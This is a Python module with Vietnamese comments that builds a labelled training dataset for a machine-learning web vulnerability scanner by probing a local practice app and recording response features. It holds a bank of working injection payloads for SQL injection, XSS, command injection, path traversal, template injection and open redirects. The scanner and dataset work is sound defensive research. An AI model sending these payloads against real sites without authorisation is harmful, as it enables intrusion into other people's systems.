"""Xây dựng bộ dữ liệu huấn luyện từ target.

Mỗi mẫu = một lần gửi payload vào một tham số GET, kèm vector đặc trưng và
nhãn lấy từ ground_truth.json (nhãn là loại lỗ hổng thật của tham số đó,
hoặc "benign" nếu tham số không mắc lỗi tương ứng với họ payload).
"""
from __future__ import annotations

import csv
import json
from dataclasses import dataclass
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

from config.settings import ScanSettings, load_payloads
from core.analyzer import find_db_error, find_reflection
from core.http_client import HttpClient, HttpResult
from ml.features import FEATURE_NAMES, extract_features
from models.target import Endpoint, Parameter, pattern_key

BASE_DIR = Path(__file__).resolve().parent.parent
DATA_DIR = BASE_DIR / "ml" / "data"
GROUND_TRUTH = BASE_DIR.parent / "target" / "ground_truth.json"

TYPE_TO_FAMILY = {
    "SQL injection": "sqli",
    "Cross-site scripting": "xss",
    "OS command injection": "cmdi",
    "Path traversal": "lfi",
    "Open redirect": "open_redirect",
    "Server-side template injection": "ssti",
}
TECHNIQUE_TO_FAMILY = {
    "path_traversal": "lfi",
    "command_injection": "cmdi",
    "open_redirect": "open_redirect",
    "ssti": "ssti",
}
FAMILIES = ("benign", "sqli", "xss", "cmdi", "lfi", "open_redirect", "ssti")

BENIGN_VALUES = ["test", "abc", "ban phim", "hello world", "123", "san pham"]

# Payload bổ sung: chỉ gồm biến thể đã kiểm chứng là THỰC SỰ kích hoạt được
# lỗi trên MiniShop (Windows + SQLite). Payload không kích hoạt được sẽ tạo
# nhãn dương nhưng đặc trưng giống benign → nhiễu nhãn, nên bị loại khỏi bank.
EXTRA_PAYLOADS = [
    {"id": "x-sqli-or-true", "payload": "' OR 1=1--", "family": "sqli"},
    {"id": "x-sqli-or-true2", "payload": "' OR 1=2--", "family": "sqli"},
    {"id": "x-sqli-or-quote", "payload": "' OR '1'='1'--", "family": "sqli"},
    {"id": "x-sqli-and-true", "payload": "%' AND 1=1--", "family": "sqli"},
    {"id": "x-sqli-hash", "payload": "' OR 1=1#", "family": "sqli"},
    {"id": "x-sqli-paren", "payload": "')--", "family": "sqli"},
    {"id": "x-sqli-time-light", "payload": "' AND 1=(SELECT COUNT(*) FROM sqlite_master WHERE randomblob(50000000))--", "family": "sqli"},
    {"id": "x-xss-svg-slash", "payload": "<svg/onload=alert(1)>", "family": "xss"},
    {"id": "x-xss-svg-space", "payload": "<svg onload=alert(1)>", "family": "xss"},
    {"id": "x-xss-body", "payload": "<body onload=alert(1)>", "family": "xss"},
    {"id": "x-xss-iframe", "payload": "<iframe src=javascript:alert(1)>", "family": "xss"},
    {"id": "x-xss-break-script", "payload": "\"><script>alert(1)</script>", "family": "xss"},
    {"id": "x-xss-script-2", "payload": "<script>alert(2)</script>", "family": "xss"},
    {"id": "x-xss-prompt", "payload": "<img src=x onerror=prompt(1)>", "family": "xss"},
    {"id": "x-xss-details", "payload": "<details open ontoggle=alert(1)>", "family": "xss"},
    {"id": "x-cmdi-and", "payload": "127.0.0.1 && echo VULN_MARKER", "family": "cmdi"},
    {"id": "x-lfi-backslash", "payload": "..\\app.py", "family": "lfi"},
    {"id": "x-lfi-dot-slash", "payload": "./../app.py", "family": "lfi"},
    {"id": "x-lfi-double-slash", "payload": "..//app.py", "family": "lfi"},
    {"id": "x-lfi-mixed", "payload": ".././app.py", "family": "lfi"},
    {"id": "x-ssti-8", "payload": "{{7*8}}", "family": "ssti"},
    {"id": "x-ssti-mul", "payload": "{{3*9}}", "family": "ssti"},
    {"id": "x-ssti-6", "payload": "{{7*6}}", "family": "ssti"},
    {"id": "x-redirect-http", "payload": "http://example.org/x", "family": "open_redirect"},
]

# Payload trong config/payloads nhưng không kích hoạt được trên MiniShop
# (chỉ chạy trên Linux/PostgreSQL, hoặc không chứa thẻ HTML).
EXCLUDED_PAYLOAD_IDS = {
    "sqli-boolean-false",
    "xss-js-uri",
    "lfi-unix-passwd",
    "lfi-double-dot",
    "cmdi-semicolon",
}


@dataclass
class Sample:
    method: str
    url: str
    param: str
    payload_id: str
    payload: str
    payload_family: str
    label: str
    features: list[float]

    def to_row(self) -> list:
        return [
            self.method,
            self.url,
            self.param,
            self.payload_id,
            self.payload,
            self.payload_family,
            self.label,
            *[f"{v:.6f}" for v in self.features],
        ]


def path_key(method: str, url: str) -> str:
    return pattern_key(method, url).split("?", 1)[0]


def load_payload_bank() -> list[dict]:
    bank: list[dict] = []
    for name, family in (("sqli", "sqli"), ("xss", "xss")):
        for item in load_payloads(name):
            if item["id"] in EXCLUDED_PAYLOAD_IDS:
                continue
            bank.append({"id": item["id"], "payload": item["payload"], "family": family})
    for item in load_payloads("common"):
        if item["id"] in EXCLUDED_PAYLOAD_IDS:
            continue
        family = TECHNIQUE_TO_FAMILY.get(item.get("technique", ""))
        if family:
            bank.append({"id": item["id"], "payload": item["payload"], "family": family})
    bank.extend(EXTRA_PAYLOADS)
    return bank


def load_truth_families(path: Path = GROUND_TRUTH) -> dict[tuple[str, str, str], set[str]]:
    """Một tham số có thể mắc nhiều họ lỗ hổng (vd /greet?name= vừa XSS vừa SSTI)."""
    data = json.loads(Path(path).read_text(encoding="utf-8"))
    out: dict[tuple[str, str, str], set[str]] = {}
    for item in data.get("vulnerabilities", {}).get("items", []):
        family = TYPE_TO_FAMILY.get(item["type"])
        if not family:
            continue
        key = path_key(item["method"], "http://truth.local" + item["path"])
        for param in item.get("params") or []:
            out.setdefault((item["method"].upper(), key, param), set()).add(family)
    return out


def send_value(
    client: HttpClient, endpoint: Endpoint, param: Parameter, value: str
) -> HttpResult:
    """Gửi một giá trị vào tham số (query hoặc body)."""
    if param.location == "body" and endpoint.form is not None:
        data = endpoint.form.base_data({param.name: value})
        return client.request(
            endpoint.form.method, endpoint.form.action, data=data, allow_redirects=False
        )
    parts = urlsplit(endpoint.url)
    base = urlunsplit((parts.scheme, parts.netloc, parts.path, "", ""))
    return client.get(base, params={param.name: value}, allow_redirects=False)


def _ambiguous(truth_families: set[str], payload_family: str, payload: str, response: HttpResult) -> bool:
    """Bỏ mẫu nhiễu: payload họ khác nhưng lại kích hoạt đúng lỗi của tham số."""
    if not truth_families or payload_family in truth_families:
        return False
    if "sqli" in truth_families and find_db_error(response.text):
        return True
    if "xss" in truth_families and "<" in payload:
        reflection = find_reflection(response.text, payload)
        if reflection.found and not reflection.escaped:
            return True
    return False


def discover_get_params(target: str, settings: ScanSettings) -> list[Endpoint]:
    """Dùng chính crawler thích ứng để tìm endpoint có tham số GET."""
    from core.scanner import Scanner

    report = Scanner(settings).scan(target, mode="adaptive", detect=False)
    endpoints = []
    for endpoint in report.endpoints:
        if endpoint.method != "GET":
            continue
        if not any(p.location == "query" for p in endpoint.params):
            continue
        endpoints.append(endpoint)
    return endpoints


def build_dataset(
    target: str,
    settings: ScanSettings | None = None,
    truth_path: Path = GROUND_TRUTH,
    verbose: bool = True,
) -> list[Sample]:
    settings = settings or ScanSettings(max_requests=400, timeout=30.0)
    truth = load_truth_families(truth_path)
    bank = load_payload_bank()
    client = HttpClient(settings)
    samples: list[Sample] = []
    try:
        endpoints = discover_get_params(target, settings)
        if verbose:
            print(f"Endpoint có tham số GET: {len(endpoints)}")
        for endpoint in endpoints:
            params = [p for p in endpoint.params if p.location == "query"]
            for param in params:
                baseline = send_value(client, endpoint, param, "test")
                if not baseline.ok:
                    continue
                truth_families = truth.get(
                    (endpoint.method, path_key(endpoint.method, endpoint.url), param.name), set()
                )

                for value in BENIGN_VALUES:
                    response = send_value(client, endpoint, param, value)
                    if not response.ok:
                        continue
                    samples.append(
                        Sample(
                            method=endpoint.method,
                            url=endpoint.url,
                            param=param.name,
                            payload_id="benign",
                            payload=value,
                            payload_family="benign",
                            label="benign",
                            features=extract_features(value, baseline, response, endpoint.url),
                        )
                    )

                for item in bank:
                    response = send_value(client, endpoint, param, item["payload"])
                    if not response.ok:
                        continue
                    if _ambiguous(truth_families, item["family"], item["payload"], response):
                        continue
                    label = item["family"] if item["family"] in truth_families else "benign"
                    samples.append(
                        Sample(
                            method=endpoint.method,
                            url=endpoint.url,
                            param=param.name,
                            payload_id=item["id"],
                            payload=item["payload"],
                            payload_family=item["family"],
                            label=label,
                            features=extract_features(item["payload"], baseline, response, endpoint.url),
                        )
                    )
                if verbose:
                    pos = sum(1 for s in samples if s.param == param.name and s.label != "benign")
                    print(f"  {endpoint.method} {endpoint.url} [{param.name}] → {len(samples)} mẫu tích luỹ, {pos} dương")
    finally:
        client.close()
    return samples


def save_dataset(samples: list[Sample], path: Path | None = None) -> Path:
    path = path or (DATA_DIR / "dataset.csv")
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle)
        writer.writerow(["method", "url", "param", "payload_id", "payload", "payload_family", "label", *FEATURE_NAMES])
        for sample in samples:
            writer.writerow(sample.to_row())
    return path
